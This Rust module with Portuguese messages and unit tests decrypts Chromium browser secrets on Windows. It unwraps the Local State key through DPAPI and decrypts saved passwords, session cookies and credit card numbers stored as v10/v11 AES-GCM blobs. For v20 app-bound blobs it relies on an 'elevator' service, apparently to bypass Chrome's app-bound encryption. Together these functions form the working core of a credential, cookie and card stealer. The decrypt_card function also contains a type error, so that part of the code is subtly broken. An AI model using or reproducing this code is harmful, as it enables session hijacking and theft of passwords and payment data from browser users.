use std::path::Path;

use aes_gcm::aead::Aead;
use aes_gcm::{Aes256Gcm, KeyInit, Nonce};
use anyhow::{anyhow, bail, Context, Result};
use base64::Engine;
use windows::core::GUID;
use windows::Win32::Foundation::{LocalFree, HLOCAL};
use windows::Win32::Security::Cryptography::{
    CryptUnprotectData, CRYPTOAPI_BLOB, CRYPTPROTECT_UI_FORBIDDEN,
};

use crate::elevator;

pub fn unprotect(blob: &[u8]) -> Result<Vec<u8>> {
    unsafe {
        let input = CRYPTOAPI_BLOB {
            cbData: blob.len() as u32,
            pbData: blob.as_ptr() as *mut u8,
        };
        let mut out = CRYPTOAPI_BLOB {
            cbData: 0,
            pbData: std::ptr::null_mut(),
        };

        CryptUnprotectData(
            &input,
            None,
            None,
            None,
            None,
            CRYPTPROTECT_UI_FORBIDDEN,
            &mut out,
        )
        .map_err(|e| anyhow!("DPAPI falhou (usuário diferente?): {e}"))?;

        let bytes = std::slice::from_raw_parts(out.pbData, out.cbData as usize).to_vec();
        let _ = LocalFree(HLOCAL(out.pbData as *mut core::ffi::c_void));
        Ok(bytes)
    }
}

pub fn key_from_local_state(path: &Path) -> Result<[u8; 32]> {
    let raw =
        std::fs::read_to_string(path).with_context(|| format!("não leu {}", path.display()))?;
    let v: serde_json::Value = serde_json::from_str(&raw).context("Local State inválido")?;
    let b64 = v["os_crypt"]["encrypted_key"]
        .as_str()
        .context("os_crypt.encrypted_key ausente")?;

    let blob = base64::engine::general_purpose::STANDARD
        .decode(b64)
        .context("chave não é base64")?;
    if !blob.starts_with(b"DPAPI") {
        bail!("prefixo DPAPI ausente na chave");
    }

    let key = unprotect(&blob[5..])?;
    key.try_into()
        .map_err(|_| anyhow!("chave com tamanho inesperado (esperado 32)"))
}

pub fn decrypt_blob(
    blob: &[u8],
    key: &[u8; 32],
    clsid: Option<&GUID>,
    elevated: bool,
) -> Result<String> {
    match blob {
        [b'v', b'1', b'0', rest @ ..] | [b'v', b'1', b'1', rest @ ..] => {
            if rest.len() < 12 + 16 {
                bail!("blob truncado");
            }
            let nonce = Nonce::from_slice(&rest[..12]);
            let cipher = Aes256Gcm::new_from_slice(key)?;
            let plain = cipher
                .decrypt(nonce, &rest[12..])
                .map_err(|_| anyhow!("AES-GCM falhou (chave de outro usuário/perfil?)"))?;
            Ok(String::from_utf8_lossy(&plain).to_string())
        }
        [b'v', b'2', b'0', ..] => {
            if !elevated {
                bail!("v20 app-bound: precisa do serviço de elevação");
            }
            let clsid = clsid.context("navegador sem CLSID conhecido para v20")?;
            let b64 = base64::engine::general_purpose::STANDARD.encode(blob);
            elevator::decrypt(&b64, clsid)
        }
        [] => bail!("blob vazio"),
        _ => {
            let plain = unprotect(blob)?;
            Ok(String::from_utf8_lossy(&plain).to_string())
        }
    }
}

pub fn decrypt_cookie(
    blob: &[u8],
    key: &[u8; 32],
    host_key: &str,
    clsid: Option<&GUID>,
    elevated: bool,
) -> Result<String> {
    use aes_gcm::aead::Payload;
    use sha2::{Digest, Sha256};

    match blob {
        [b'v', b'1', b'0', rest @ ..] | [b'v', b'1', b'1', rest @ ..] => {
            if rest.len() < 12 + 16 {
                bail!("blob truncado");
            }
            let nonce = Nonce::from_slice(&rest[..12]);
            let cipher = Aes256Gcm::new_from_slice(key)?;
            let aad = Sha256::digest(host_key.as_bytes());

            if let Ok(plain) = cipher.decrypt(
                nonce,
                Payload {
                    msg: &rest[12..],
                    aad: &aad,
                },
            ) {
                return Ok(String::from_utf8_lossy(&plain).to_string());
            }

            let plain = cipher
                .decrypt(
                    nonce,
                    Payload {
                        msg: &rest[12..],
                        aad: &[],
                    },
                )
                .map_err(|_| anyhow!("AES-GCM falhou (chave de outro usuário?)"))?;
            Ok(String::from_utf8_lossy(&plain).to_string())
        }
        [b'v', b'2', b'0', ..] => {
            if !elevated {
                bail!("v20 app-bound: precisa do serviço de elevação");
            }
            let clsid = clsid.context("navegador sem CLSID conhecido para v20")?;
            let b64 = base64::engine::general_purpose::STANDARD.encode(blob);
            elevator::decrypt(&b64, clsid)
        }
        [] => bail!("blob vazio"),
        _ => {
            let plain = unprotect(blob)?;
            Ok(String::from_utf8_lossy(&plain).to_string())
        }
    }
}

pub fn decrypt_card(
    blob: &[u8],
    key: &[u8; 32],
    guid: &str,
    clsid: Option<&GUID>,
    elevated: bool,
) -> Result<String> {
    use aes_gcm::aead::Payload;
    use sha2::{Digest, Sha256};

    match blob {
        [b'v', b'1', b'0', rest @ ..] | [b'v', b'1', b'1', rest @ ..] => {
            if rest.len() < 12 + 16 {
                bail!("blob truncado");
            }
            let nonce = Nonce::from_slice(&rest[..12]);
            let cipher = Aes256Gcm::new_from_slice(key)?;

            let candidates: [Vec<u8>; 2] = vec![
                Vec::new(),
                Sha256::digest(guid.as_bytes()).to_vec(),
            ];

            for aad in &candidates {
                if let Ok(plain) = cipher.decrypt(
                    nonce,
                    Payload {
                        msg: &rest[12..],
                        aad,
                    },
                ) {
                    let text = String::from_utf8_lossy(&plain).to_string();
                    if !text.is_empty() && text.chars().all(|c| c.is_ascii_digit()) {
                        return Ok(text);
                    }
                }
            }

            let plain = cipher
                .decrypt(
                    nonce,
                    Payload {
                        msg: &rest[12..],
                        aad: guid.as_bytes(),
                    },
                )
                .map_err(|_| anyhow!("AES-GCM falhou (chave de outro usuário?)"))?;
            Ok(String::from_utf8_lossy(&plain).to_string())
        }
        [b'v', b'2', b'0', ..] => {
            if !elevated {
                bail!("v20 app-bound: precisa do serviço de elevação");
            }
            let clsid = clsid.context("navegador sem CLSID conhecido para v20")?;
            let b64 = base64::engine::general_purpose::STANDARD.encode(blob);
            elevator::decrypt(&b64, clsid)
        }
        [] => bail!("blob vazio"),
        _ => {
            let plain = unprotect(blob)?;
            Ok(String::from_utf8_lossy(&plain).to_string())
        }
    }
}


#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn v10_ida_e_volta() {
        let key = [7u8; 32];
        let nonce = [1u8; 12];

        let cipher = Aes256Gcm::new_from_slice(&key).unwrap();
        let ct = cipher
            .encrypt(Nonce::from_slice(&nonce), &b"hunter2"[..])
            .unwrap();

        let mut blob = b"v10".to_vec();
        blob.extend_from_slice(&nonce);
        blob.extend_from_slice(&ct);

        assert_eq!(decrypt_blob(&blob, &key, None, false).unwrap(), "hunter2");
    }

    #[test]
    fn v11_usa_mesmo_formato() {
        let key = [3u8; 32];
        let nonce = [9u8; 12];

        let cipher = Aes256Gcm::new_from_slice(&key).unwrap();
        let ct = cipher
            .encrypt(Nonce::from_slice(&nonce), &b"abc"[..])
            .unwrap();

        let mut blob = b"v11".to_vec();
        blob.extend_from_slice(&nonce);
        blob.extend_from_slice(&ct);

        assert_eq!(decrypt_blob(&blob, &key, None, false).unwrap(), "abc");
    }

    #[test]
    fn v20_sem_elevacao_falha() {
        let blob = b"v20qualquercoisa".to_vec();
        assert!(decrypt_blob(&blob, &[0u8; 32], None, false).is_err());
    }

    #[test]
    fn blob_truncado_falha() {
        assert!(decrypt_blob(b"v10curto", &[0u8; 32], None, false).is_err());
    }

    #[test]
    fn cookie_com_aad() {
        use aes_gcm::aead::Payload;
        use sha2::{Digest, Sha256};

        let key = [5u8; 32];
        let nonce = [2u8; 12];
        let aad = Sha256::digest(b".exemplo.com");

        let cipher = Aes256Gcm::new_from_slice(&key).unwrap();
        let ct = cipher
            .encrypt(
                Nonce::from_slice(&nonce),
                Payload {
                    msg: &b"token"[..],
                    aad: &aad,
                },
            )
            .unwrap();

        let mut blob = b"v10".to_vec();
        blob.extend_from_slice(&nonce);
        blob.extend_from_slice(&ct);

        assert_eq!(
            decrypt_cookie(&blob, &key, ".exemplo.com", None, false).unwrap(),
            "token"
        );
    }

    #[test]
    fn cookie_sem_aad_ainda_funciona() {
        let key = [6u8; 32];
        let nonce = [3u8; 12];

        let cipher = Aes256Gcm::new_from_slice(&key).unwrap();
        let ct = cipher
            .encrypt(Nonce::from_slice(&nonce), &b"velho"[..])
            .unwrap();

        let mut blob = b"v10".to_vec();
        blob.extend_from_slice(&nonce);
        blob.extend_from_slice(&ct);

        assert_eq!(
            decrypt_cookie(&blob, &key, ".exemplo.com", None, false).unwrap(),
            "velho"
        );
    }
}